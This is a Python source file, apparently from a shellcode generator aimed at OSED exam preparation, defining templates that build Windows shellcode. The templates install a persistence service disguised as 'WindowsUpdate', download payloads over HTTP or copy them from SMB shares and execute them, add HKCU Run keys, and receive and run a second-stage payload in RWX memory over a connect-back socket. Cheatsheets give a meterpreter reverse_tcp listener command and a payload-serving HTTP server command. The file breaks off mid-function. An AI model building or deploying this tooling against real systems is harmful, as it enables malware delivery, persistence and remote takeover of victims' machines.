    service_name: str = "WindowsUpdate",
    service_display_name: str = "Windows Update Service",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the service_persist reference workflow.

    LoadLibraryA(advapi32.dll) ->
    OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE) ->
    CreateServiceA(13 args) ->
    StartServiceA(handle, 0, NULL) ->
    CloseServiceHandle x2 -> exit

    Installs and starts a Windows service for persistence.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_service_persist",
        blocks=(
            Block("entry", (
                ConstructString("advapi_dll", "advapi32.dll"),
                ConstructString("svc_name", service_name),
                ConstructString("svc_display", service_display_name),
                ConstructString("exe_path", exe_path),
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("advapi_dll"),),
                    result="advapi_base",
                ),
                CallAPI(
                    "OpenSCManagerA",
                    arguments=(
                        Immediate(0),       # lpMachineName = NULL (local)
                        Immediate(0),       # lpDatabaseName = NULL
                        Immediate(0x0002),  # SC_MANAGER_CREATE_SERVICE
                    ),
                    result="scm_handle",
                ),
                Compare("scm_handle", SuccessPredicate.NONZERO,
                        true_block="create_svc", false_block="fail"),
            )),
            Block("create_svc", (
                CallAPI(
                    "CreateServiceA",
                    arguments=(
                        NameRef("scm_handle"),
                        AddressOf("svc_name"),
                        AddressOf("svc_display"),
                        Immediate(0xF01FF),  # SERVICE_ALL_ACCESS
                        Immediate(0x10),     # SERVICE_WIN32_OWN_PROCESS
                        Immediate(0x02),     # SERVICE_AUTO_START
                        Immediate(0x00),     # SERVICE_ERROR_IGNORE
                        AddressOf("exe_path"),
                        Immediate(0),        # lpLoadOrderGroup = NULL
                        Immediate(0),        # lpdwTagId = NULL
                        Immediate(0),        # lpDependencies = NULL
                        Immediate(0),        # lpServiceStartName = NULL (LocalSystem)
                        Immediate(0),        # lpPassword = NULL
                    ),
                    result="svc_handle",
                ),
                Compare("svc_handle", SuccessPredicate.NONZERO,
                        true_block="start_svc", false_block="cleanup_scm"),
            )),
            Block("start_svc", (
                CallAPI(
                    "StartServiceA",
                    arguments=(
                        NameRef("svc_handle"),
                        Immediate(0),       # dwNumServiceArgs = 0
                        Immediate(0),       # lpServiceArgVectors = NULL
                    ),
                    result="start_ret",
                ),
                CallAPI(
                    "CloseServiceHandle",
                    arguments=(NameRef("svc_handle"),),
                ),
                CallAPI(
                    "CloseServiceHandle",
                    arguments=(NameRef("scm_handle"),),
                ),
                Compare("start_ret", SuccessPredicate.NONZERO,
                        true_block="success", false_block="fail"),
            )),
            Block("cleanup_scm", (
                CallAPI(
                    "CloseServiceHandle",
                    arguments=(NameRef("scm_handle"),),
                ),
                Jump("fail"),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRServicePersistTemplate(WorkflowTemplate):
    """IR-backed service_persist template (SCM service installation)."""

    def __init__(self) -> None:
        super().__init__(build_service_persist_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_service_persist_workflow(
            exe_path=config.exe_path or r"C:\Users\Public\payload.exe",
            service_name=config.service_name or "WindowsUpdate",
            service_display_name=config.service_display_name or "Windows Update Service",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        exe = config.exe_path or r"C:\Users\Public\payload.exe"
        svc = config.service_name or "WindowsUpdate"
        return [
            ("Service name", svc),
            ("Binary path", exe),
            ("Start type", "SERVICE_AUTO_START (0x02)"),
            ("Requires admin/SYSTEM privileges", ""),
        ]



# ---------------------------------------------------------------------------
# MessageBoxA workflow (proof-of-concept)
# ---------------------------------------------------------------------------


def build_messagebox_workflow(
    message_text: str = "Hello from shellcode!",
    message_title: str = "Shellcode PoC",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the messagebox reference workflow.

    LoadLibraryA(user32.dll) -> MessageBoxA(NULL, text, title, MB_OK) -> exit

    Simple proof-of-concept that displays a message box. Useful for exam
    validation and demonstrating LoadLibraryA + API resolution chain.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_messagebox",
        blocks=(
            Block("entry", (
                ConstructString("user32_dll", "user32.dll"),
                ConstructString("msg_text", message_text),
                ConstructString("msg_title", message_title),
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("user32_dll"),),
                    result="user32_base",
                ),
                Compare("user32_base", SuccessPredicate.NONZERO,
                        true_block="show_msg", false_block="fail"),
            )),
            Block("show_msg", (
                CallAPI(
                    "MessageBoxA",
                    arguments=(
                        Immediate(0),           # hWnd = NULL
                        AddressOf("msg_text"),
                        AddressOf("msg_title"),
                        Immediate(0),           # MB_OK
                    ),
                    result="msgbox_ret",
                ),
                Jump("success"),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRMessageBoxTemplate(WorkflowTemplate):
    """IR-backed messagebox template (proof-of-concept)."""

    def __init__(self) -> None:
        super().__init__(build_messagebox_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_messagebox_workflow(
            message_text=config.message_text or "Hello from shellcode!",
            message_title=config.message_title or "Shellcode PoC",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("Message text", config.message_text or "Hello from shellcode!"),
            ("Title", config.message_title or "Shellcode PoC"),
            ("Loads user32.dll via LoadLibraryA", ""),
            ("MB_OK (dismiss to continue)", ""),
        ]


# ---------------------------------------------------------------------------
# File write workflow (CreateFileA + WriteFile + CloseHandle)
# ---------------------------------------------------------------------------


def build_file_write_workflow(
    dst_path: str = r"C:\Users\Public\output.txt",
    file_content: str = "Written by shellcode",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the file_write reference workflow.

    CreateFileA(dst, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, NORMAL, NULL) ->
    lstrlenA(content) ->
    WriteFile(handle, &content, len, &written, NULL) ->
    CloseHandle(handle) -> exit

    Demonstrates the full CreateFileA (7 args) + WriteFile chain.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_file_write",
        blocks=(
            Block("entry", (
                ConstructString("dst_path", dst_path),
                ConstructString("file_content", file_content),
                AllocateLocal("bytes_written"),
                CallAPI(
                    "CreateFileA",
                    arguments=(
                        AddressOf("dst_path"),
                        Immediate(0x40000000),  # GENERIC_WRITE
                        Immediate(0),           # dwShareMode = 0 (exclusive)
                        Immediate(0),           # lpSecurityAttributes = NULL
                        Immediate(2),           # CREATE_ALWAYS
                        Immediate(0x80),        # FILE_ATTRIBUTE_NORMAL
                        Immediate(0),           # hTemplateFile = NULL
                    ),
                    result="hfile",
                ),
                Compare("hfile", SuccessPredicate.NONZERO,
                        true_block="write_file", false_block="fail"),
            )),
            Block("write_file", (
                CallAPI(
                    "lstrlenA",
                    arguments=(AddressOf("file_content"),),
                    result="content_len",
                ),
                CallAPI(
                    "WriteFile",
                    arguments=(
                        NameRef("hfile"),
                        AddressOf("file_content"),
                        NameRef("content_len"),
                        AddressOf("bytes_written"),
                        Immediate(0),           # lpOverlapped = NULL
                    ),
                    result="write_ret",
                ),
                CallAPI(
                    "CloseHandle",
                    arguments=(NameRef("hfile"),),
                ),
                Compare("write_ret", SuccessPredicate.NONZERO,
                        true_block="success", false_block="fail"),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRFileWriteTemplate(WorkflowTemplate):
    """IR-backed file_write template (CreateFileA + WriteFile)."""

    def __init__(self) -> None:
        super().__init__(build_file_write_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_file_write_workflow(
            dst_path=config.dst_path or r"C:\Users\Public\output.txt",
            file_content=config.file_content or "Written by shellcode",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        dst = config.dst_path or r"C:\Users\Public\output.txt"
        content = config.file_content or "Written by shellcode"
        return [
            ("Destination file", dst),
            ("Content written", content),
            ("Uses CreateFileA (7 args) + WriteFile", ""),
            ("CREATE_ALWAYS overwrites existing", ""),
        ]


# ---------------------------------------------------------------------------
# Folder path exec workflow (SHGetFolderPathA + download/copy + execute)
# ---------------------------------------------------------------------------

# CSIDL constants for SHGetFolderPathA
_CSIDL_DESKTOP = 0x0000
_CSIDL_APPDATA = 0x001A


def build_folder_path_exec_workflow(
    src_path: str = r"\\host\share\payload.exe",
    filename: str = r"\payload.exe",
    csidl: int = _CSIDL_DESKTOP,
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the folder_path_exec reference workflow.

    LoadLibraryA(shell32.dll) ->
    SHGetFolderPathA(NULL, CSIDL, NULL, 0, buf) ->
    lstrcatA(buf, filename) ->
    CopyFileA(src, buf, FALSE) ->
    WinExec(buf, SW_HIDE) -> exit

    Uses SHGetFolderPathA to resolve a known folder (Desktop, AppData, etc.)
    at runtime, then copies a file there and executes it. The CSIDL constant
    selects the folder: 0x00 = Desktop, 0x1A = AppData, 0x05 = My Documents.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_folder_path_exec",
        blocks=(
            Block("entry", (
                ConstructString("shell32_dll", "shell32.dll"),
                ConstructString("src_path", src_path),
                ConstructString("filename", filename),
                AllocateStruct("dest_buf", "CHAR_BUFFER_260"),
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("shell32_dll"),),
                    result="shell32_base",
                ),
                CallAPI(
                    "SHGetFolderPathA",
                    arguments=(
                        Immediate(0),       # hwnd = NULL
                        Immediate(csidl),   # csidl (folder ID)
                        Immediate(0),       # hToken = NULL (current user)
                        Immediate(0),       # dwFlags = 0
                        AddressOf("dest_buf"),
                    ),
                    result="shget_ret",
                ),
                Compare("shget_ret", SuccessPredicate.ZERO,
                        true_block="build_path", false_block="fail"),
            )),
            Block("build_path", (
                CallAPI(
                    "lstrcatA",
                    arguments=(
                        AddressOf("dest_buf"),
                        AddressOf("filename"),
                    ),
                ),
                CallAPI(
                    "CopyFileA",
                    arguments=(
                        AddressOf("src_path"),
                        AddressOf("dest_buf"),
                        Immediate(0),       # bFailIfExists = FALSE
                    ),
                    result="copy_ret",
                ),
                Compare("copy_ret", SuccessPredicate.NONZERO,
                        true_block="run_payload", false_block="fail"),
            )),
            Block("run_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dest_buf"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare("exec_ret", SuccessPredicate.NONZERO,
                        true_block="success", false_block="fail"),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRFolderPathExecTemplate(WorkflowTemplate):
    """IR-backed folder_path_exec template (SHGetFolderPathA path discovery)."""

    def __init__(self) -> None:
        super().__init__(build_folder_path_exec_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_folder_path_exec_workflow(
            src_path=config.src_path or r"\\host\share\payload.exe",
            filename=config.dst_path or r"\payload.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        src = config.src_path or r"\\host\share\payload.exe"
        fname = config.dst_path or r"\payload.exe"
        return [
            ("Source path", src),
            ("Appended filename", fname),
            ("Folder via SHGetFolderPathA (CSIDL_DESKTOP)", ""),
            ("Copies then executes via WinExec", ""),
        ]


# ---------------------------------------------------------------------------
# Profile directory exec workflow (OpenProcessToken + GetUserProfileDirectoryA)
# ---------------------------------------------------------------------------


def build_profile_dir_exec_workflow(
    src_path: str = r"\\host\share\payload.exe",
    filename: str = r"\payload.exe",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the profile_dir_exec reference workflow.

    LoadLibraryA(advapi32.dll) ->
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken) ->
    LoadLibraryA(userenv.dll) ->
    GetUserProfileDirectoryA(hToken, buf, &size) ->
    lstrcatA(buf, filename) ->
    MoveFileA(src, buf) ->
    CreateProcessA(NULL, buf, ...) -> exit

    Uses OpenProcessToken + GetUserProfileDirectoryA to resolve the full
    user profile path (e.g. C:\\Users\\username) at runtime, then moves a
    file there and executes it via CreateProcessA. This is the alternative
    to GetUserNameA + manual path concatenation.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_profile_dir_exec",
        blocks=(
            Block("entry", (
                ConstructString("advapi_dll", "advapi32.dll"),
                ConstructString("userenv_dll", "userenv.dll"),
                ConstructString("src_path", src_path),
                ConstructString("filename", filename),
                AllocateStruct("dest_buf", "CHAR_BUFFER_260"),
                AllocateLocal("token_handle"),
                AllocateLocal("buf_size"),
                AllocateStruct("si", "STARTUPINFOA"),
                AllocateStruct("pi", "PROCESS_INFORMATION"),

                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("advapi_dll"),),
                    result="advapi_base",
                ),
                StoreLocal("buf_size", Immediate(260)),
                CallAPI(
                    "OpenProcessToken",
                    arguments=(
                        Immediate(_CURRENT_PROCESS_HANDLE),
                        Immediate(0x0008),  # TOKEN_QUERY
                        AddressOf("token_handle"),
                    ),
                    result="opt_ret",
                ),
                Compare("opt_ret", SuccessPredicate.NONZERO,
                        true_block="get_profile", false_block="fail"),
            )),
            Block("get_profile", (
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("userenv_dll"),),
                    result="userenv_base",
                ),
                CallAPI(
                    "GetUserProfileDirectoryA",
                    arguments=(
                        NameRef("token_handle"),
                        AddressOf("dest_buf"),
                        AddressOf("buf_size"),
                    ),
                    result="gpd_ret",
                ),
                Compare("gpd_ret", SuccessPredicate.NONZERO,
                        true_block="build_path", false_block="fail"),
            )),
            Block("build_path", (
                CallAPI(
                    "lstrcatA",
                    arguments=(
                        AddressOf("dest_buf"),
                        AddressOf("filename"),
                    ),
                ),
                CallAPI(
                    "MoveFileA",
                    arguments=(
                        AddressOf("src_path"),
                        AddressOf("dest_buf"),
                    ),
                    result="move_ret",
                ),
                Compare("move_ret", SuccessPredicate.NONZERO,
                        true_block="run_payload", false_block="fail"),
            )),
            Block("run_payload", (
                ZeroStruct("si"),
                WriteStructField("si", "cb", Immediate(0x44)),
                ZeroStruct("pi"),
                CallAPI(
                    "CreateProcessA",
                    arguments=(
                        Immediate(0),       # lpApplicationName = NULL
                        AddressOf("dest_buf"),
                        Immediate(0),       # lpProcessAttributes = NULL
                        Immediate(0),       # lpThreadAttributes = NULL
                        Immediate(0),       # bInheritHandles = FALSE
                        Immediate(0),       # dwCreationFlags = 0
                        Immediate(0),       # lpEnvironment = NULL
                        Immediate(0),       # lpCurrentDirectory = NULL
                        AddressOf("si"),
                        AddressOf("pi"),
                    ),
                    result="cpa_ret",
                ),
                Compare("cpa_ret", SuccessPredicate.NONZERO,
                        true_block="success", false_block="fail"),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRProfileDirExecTemplate(WorkflowTemplate):
    """IR-backed profile_dir_exec template (GetUserProfileDirectoryA path discovery)."""

    def __init__(self) -> None:
        super().__init__(build_profile_dir_exec_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_profile_dir_exec_workflow(
            src_path=config.src_path or r"\\host\share\payload.exe",
            filename=config.dst_path or r"\payload.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        src = config.src_path or r"\\host\share\payload.exe"
        fname = config.dst_path or r"\payload.exe"
        return [
            ("Source path", src),
            ("Appended filename", fname),
            ("Path via OpenProcessToken + GetUserProfileDirectoryA", ""),
            ("Moves file then executes via CreateProcessA (10 args)", ""),
        ]


# ---------------------------------------------------------------------------
# Staged socket execution workflow (recv shellcode + execute in memory)
# ---------------------------------------------------------------------------


def build_staged_socket_workflow(
    lhost: str = "127.0.0.1",
    lport: int = 4444,
    alloc_size: int = 0x1000,
    exit_strategy: ExitStrategy = ExitStrategy.THREAD_ONLY,
) -> Workflow:
    """Build the staged_socket reference workflow.

    WSAStartup -> WSASocketA -> connect(lhost:lport) ->
    VirtualAlloc(NULL, size, MEM_COMMIT|RESERVE, PAGE_RWX) ->
    recv(socket, alloc, size, 0) ->
    CreateThread(NULL, 0, alloc, NULL, 0, NULL) ->
    WaitForSingleObject(thread, INFINITE) -> exit

    Receives a second-stage payload over TCP into executable memory and
    runs it in a new thread. This is the classic staged execution pattern:
    the first stage (this shellcode) is small and connects back; the
    listener sends the real payload which executes in-process.

    Default exit_strategy is THREAD_ONLY so the host process survives.
    """
    port_be = _socket.htons(lport)
    ip_le = _struct.unpack("<I", _socket.inet_aton(lhost))[0]

    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_staged_socket",
        blocks=(
            Block("entry", (
                DefineConstant("sin_port_be", port_be),
                DefineConstant("sin_addr_le", ip_le),
                DefineConstant("af_inet", 2),
                AllocateStruct("wsadata", "WSADATA"),
                AllocateStruct("sa", "sockaddr_in"),
                CallAPI(
                    "WSAStartup",
                    arguments=(Immediate(0x0202), AddressOf("wsadata")),
                    result="wsa_ret",
                ),
                Compare("wsa_ret", SuccessPredicate.ZERO,
                        true_block="create_socket", false_block="fail"),
            )),
            Block("create_socket", (
                CallAPI(
                    "WSASocketA",
                    arguments=(
                        Immediate(2),    # AF_INET
                        Immediate(1),    # SOCK_STREAM
                        Immediate(6),    # IPPROTO_TCP
                        Immediate(0),
                        Immediate(0),
                        Immediate(0),
                    ),
                    result="socket_handle",
                ),
                Compare("socket_handle", SuccessPredicate.INVALID_HANDLE,
                        true_block="connect_socket", false_block="fail"),
            )),
            Block("connect_socket", (
                ZeroStruct("sa"),
                WriteStructField("sa", "sin_family", NameRef("af_inet")),
                WriteStructField("sa", "sin_port", NameRef("sin_port_be")),
                WriteStructField("sa", "sin_addr", NameRef("sin_addr_le")),
                CallAPI(
                    "connect",
                    arguments=(
                        NameRef("socket_handle"),
                        AddressOf("sa"),
                        Immediate(0x10),
                    ),
                    result="conn_ret",
                ),
                Compare("conn_ret", SuccessPredicate.ZERO,
                        true_block="alloc_memory", false_block="fail"),
            )),
            Block("alloc_memory", (
                CallAPI(
                    "VirtualAlloc",
                    arguments=(
                        Immediate(0),           # lpAddress = NULL
                        Immediate(alloc_size),  # dwSize
                        Immediate(0x3000),      # MEM_COMMIT | MEM_RESERVE
                        Immediate(0x40),        # PAGE_EXECUTE_READWRITE
                    ),
                    result="rwx_buf",
                ),
                Compare("rwx_buf", SuccessPredicate.NONZERO,
                        true_block="recv_stage", false_block="fail"),
            )),
            Block("recv_stage", (
                CallAPI(
                    "recv",
                    arguments=(
                        NameRef("socket_handle"),
                        NameRef("rwx_buf"),
                        Immediate(alloc_size),
                        Immediate(0),           # flags = 0
                    ),
                    result="recv_ret",
                ),
                Compare("recv_ret", SuccessPredicate.NONZERO,
                        true_block="exec_stage", false_block="fail"),
            )),
            Block("exec_stage", (
                CallAPI(
                    "CreateThread",
                    arguments=(
                        Immediate(0),       # lpThreadAttributes = NULL
                        Immediate(0),       # dwStackSize = 0
                        NameRef("rwx_buf"), # lpStartAddress
                        Immediate(0),       # lpParameter = NULL
                        Immediate(0),       # dwCreationFlags = 0
                        Immediate(0),       # lpThreadId = NULL
                    ),
                    result="hthread",
                ),
                Compare("hthread", SuccessPredicate.NONZERO,
                        true_block="wait_thread", false_block="fail"),
            )),
            Block("wait_thread", (
                CallAPI(
                    "WaitForSingleObject",
                    arguments=(
                        NameRef("hthread"),
                        Immediate(0xFFFFFFFF),  # INFINITE
                    ),
                ),
                Jump("success"),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRStagedSocketTemplate(WorkflowTemplate):
    """IR-backed staged_socket template (recv + execute in memory)."""

    def __init__(self) -> None:
        super().__init__(build_staged_socket_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_staged_socket_workflow(
            lhost=config.lhost,
            lport=config.lport,
            alloc_size=config.alloc_size or 0x1000,
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        size = config.alloc_size or 0x1000
        return [
            ("Connect back to", f"{config.lhost}:{config.lport}"),
            ("RWX allocation size", f"0x{size:X} ({size} bytes)"),
            ("Listener sends second-stage payload", ""),
            ("Stage executes in-process via CreateThread", ""),
            ("Start listener", f"msfconsole -x 'use multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST {config.lhost}; set LPORT {config.lport}; run'"),
        ]


# ---------------------------------------------------------------------------
# Download + persist workflow (URLDownloadToFileA + HKCU Run key)
# ---------------------------------------------------------------------------


def build_download_persist_workflow(
    url: str = "http://host/payload.exe",
    dst_path: str = r"C:\Users\Public\payload.exe",
    reg_key_path: str = _DEFAULT_REG_KEY,
    reg_value_name: str = "WindowsUpdate",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the download_persist reference workflow.

    LoadLibraryA(urlmon.dll) ->
    URLDownloadToFileA(NULL, url, dst, 0, NULL) ->
    LoadLibraryA(advapi32.dll) ->
    RegOpenKeyExA(HKCU, Run, KEY_SET_VALUE) ->
    lstrlenA(dst) ->
    RegSetValueExA(key, value_name, REG_SZ, dst, len) ->
    RegCloseKey ->
    WinExec(dst) -> exit

    Downloads a file from HTTP, writes it to the HKCU Run key for boot
    persistence, then executes it. Combines the url_download and
    registry_persistence patterns into a single workflow.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_download_persist",
        blocks=(
            Block("entry", (
                ConstructString("urlmon_dll", "urlmon.dll"),
                ConstructString("advapi_dll", "advapi32.dll"),
                ConstructString("url", url),
                ConstructString("dst_path", dst_path),
                ConstructString("reg_key_path", reg_key_path),
                ConstructString("reg_value_name", reg_value_name),
                AllocateLocal("hkey_out"),
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("urlmon_dll"),),
                    result="urlmon_base",
                ),
                CallAPI(
                    "URLDownloadToFileA",
                    arguments=(
                        Immediate(0),          # pCaller = NULL
                        AddressOf("url"),
                        AddressOf("dst_path"),
                        Immediate(0),          # dwReserved
                        Immediate(0),          # lpfnCB = NULL
                    ),
                    result="dl_ret",
                ),
                Compare("dl_ret", SuccessPredicate.ZERO,
                        true_block="persist", false_block="fail"),
            )),
            Block("persist", (
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("advapi_dll"),),
                    result="advapi_base",
                ),
                CallAPI(
                    "RegOpenKeyExA",
                    arguments=(
                        Immediate(0x80000001),  # HKEY_CURRENT_USER
                        AddressOf("reg_key_path"),
                        Immediate(0),
                        Immediate(0x0002),      # KEY_SET_VALUE
                        AddressOf("hkey_out"),
                    ),
                    result="reg_open_ret",
                ),
                Compare("reg_open_ret", SuccessPredicate.ZERO,
                        true_block="set_value", false_block="run_anyway"),
            )),
            Block("set_value", (
                CallAPI(
                    "lstrlenA",
                    arguments=(AddressOf("dst_path"),),
                    result="path_len",
                ),
                CallAPI(
                    "RegSetValueExA",
                    arguments=(
                        NameRef("hkey_out"),
                        AddressOf("reg_value_name"),
                        Immediate(0),           # Reserved
                        Immediate(1),           # REG_SZ
                        AddressOf("dst_path"),
                        NameRef("path_len"),
                    ),
                ),
                CallAPI(
                    "RegCloseKey",
                    arguments=(NameRef("hkey_out"),),
                ),
                Jump("run_payload"),
            )),
            Block("run_anyway", (
                Jump("run_payload"),
            )),
            Block("run_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dst_path"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare("exec_ret", SuccessPredicate.NONZERO,
                        true_block="success", false_block="fail"),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRDownloadPersistTemplate(WorkflowTemplate):
    """IR-backed download_persist template (URLDownloadToFileA + HKCU Run key)."""

    def __init__(self) -> None:
        super().__init__(build_download_persist_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_download_persist_workflow(
            url=config.url or "http://host/payload.exe",
            dst_path=config.dst_path or r"C:\Users\Public\payload.exe",
            reg_key_path=config.reg_key_path or _DEFAULT_REG_KEY,
            reg_value_name=config.reg_value_name or "WindowsUpdate",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        url = config.url or "http://host/payload.exe"
        dst = config.dst_path or r"C:\Users\Public\payload.exe"
        key = config.reg_key_path or _DEFAULT_REG_KEY
        val = config.reg_value_name or "WindowsUpdate"
        return [
            ("Download URL", url),
            ("Destination path", dst),
            ("Registry key", f"HKCU\\{key}"),
            ("Value name", val),
            ("Start HTTP server", "python3 -m http.server 80 --directory /path/to/payloads"),
            ("Downloads, persists via Run key, then executes", ""),
        ]


# ---------------------------------------------------------------------------
# URL download + MoveFileA + execute workflow
# ---------------------------------------------------------------------------


def build_url_download_move_exec_workflow(
    url: str = "http://192.168.1.10/met.exe",
    staging_path: str = r"C:\Users\Public\met.exe",
    dst_path: str = r"C:\Windows\Temp\met.exe",
    exit_strategy: ExitStrategy = ExitStrategy.TERMINATE_PROCESS,
) -> Workflow:
    """Build the url_download_move_exec reference workflow.

    LoadLibraryA(urlmon.dll) -> URLDownloadToFileA(NULL, url, staging, 0, NULL)
    -> MoveFileA(staging, dst) -> WinExec(dst, SW_HIDE) -> exit

    Downloads via URLDownloadToFileA to a staging location, moves the file
    to the final destination with MoveFileA, then executes it. Covers the
    OSED exam variant that combines HTTP download with MoveFileA.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_url_download_move_exec",
        blocks=(
            Block("entry", (
                ConstructString("urlmon_dll", "urlmon.dll"),
                ConstructString("url", url),
                ConstructString("staging_path", staging_path),
                ConstructString("dst_path", dst_path),
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("urlmon_dll"),),
                    result="urlmon_base",
                ),
                CallAPI(
                    "URLDownloadToFileA",
                    arguments=(
                        Immediate(0),          # pCaller = NULL
                        AddressOf("url"),
                        AddressOf("staging_path"),
                        Immediate(0),          # dwReserved
                        Immediate(0),          # lpfnCB = NULL
                    ),
                    result="dl_ret",
                ),
                Compare(
                    "dl_ret",
                    SuccessPredicate.ZERO,      # S_OK == 0
                    true_block="move_phase",
                    false_block="fail",
                ),
            )),
            Block("move_phase", (
                CallAPI(
                    "MoveFileA",
                    arguments=(
                        AddressOf("staging_path"),
                        AddressOf("dst_path"),
                    ),
                    result="move_ret",
                ),
                Compare(
                    "move_ret",
                    SuccessPredicate.NONZERO,
                    true_block="run_payload",
                    false_block="fail",
                ),
            )),
            Block("run_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dst_path"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare(
                    "exec_ret",
                    SuccessPredicate.NONZERO,
                    true_block="success",
                    false_block="fail",
                ),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRUrlDownloadMoveExecTemplate(WorkflowTemplate):
    """IR-backed url_download_move_exec template for CLI integration."""

    def __init__(self) -> None:
        super().__init__(build_url_download_move_exec_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_url_download_move_exec_workflow(
            url=config.url or "http://192.168.1.10/met.exe",
            staging_path=config.src_path or r"C:\Users\Public\met.exe",
            dst_path=config.dst_path or r"C:\Windows\Temp\met.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        url = config.url or "http://192.168.1.10/met.exe"
        staging = config.src_path or r"C:\Users\Public\met.exe"
        dst = config.dst_path or r"C:\Windows\Temp\met.exe"
        return [
            ("Start HTTP server", "python3 -m http.server 80 --directory /path/to/payloads"),
            ("Download URL", url),
            ("Staging path (URLDownloadToFileA)", staging),
            ("Final path (MoveFileA + WinExec)", dst),
            ("Downloads, moves, then executes", ""),
        ]


# ---------------------------------------------------------------------------
# Copy to user profile + CreateProcessA workflow (OSED exam pattern)
# ---------------------------------------------------------------------------


def build_copy_userprofile_exec_workflow(
    src_path: str = r"\\192.168.1.10\share\met.exe",
    path_prefix: str = r"C:\Users" + "\\",
    path_suffix: str = r"\met.exe",
    exit_strategy: ExitStrategy = ExitStrategy.TERMINATE_PROCESS,
) -> Workflow:
    """Build the copy_userprofile_exec reference workflow.

    GetUserNameA -> lstrcpyA/lstrcatA to build C:\\Users\\<user>\\met.exe ->
    CopyFileExA(smb_src, dest, NULL, NULL, NULL, 0) ->
    CreateProcessA(NULL, dest, ..., &si, &pi) ->
    TerminateProcess(-1, 0)

    Matches the OSED exam pattern: dynamic user path resolution,
    CopyFileExA with 6 arguments, and CreateProcessA with full
    STARTUPINFOA/PROCESS_INFORMATION structs.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    entry, build_path = _username_path_entry_blocks(path_prefix, path_suffix)
    return Workflow(
        name="ir_copy_userprofile_exec",
        blocks=(
            entry,
            build_path,
            Block("use_path", (
                ConstructString("src_path", src_path),
                CallAPI(
                    "CopyFileExA",
                    arguments=(
                        AddressOf("src_path"),
                        AddressOf("dest_path_buf"),
                        Immediate(0),  # lpProgressRoutine = NULL
                        Immediate(0),  # lpData = NULL
                        Immediate(0),  # pbCancel = NULL
                        Immediate(0),  # dwCopyFlags = 0
                    ),
                    result="copy_ret",
                ),
                Compare(
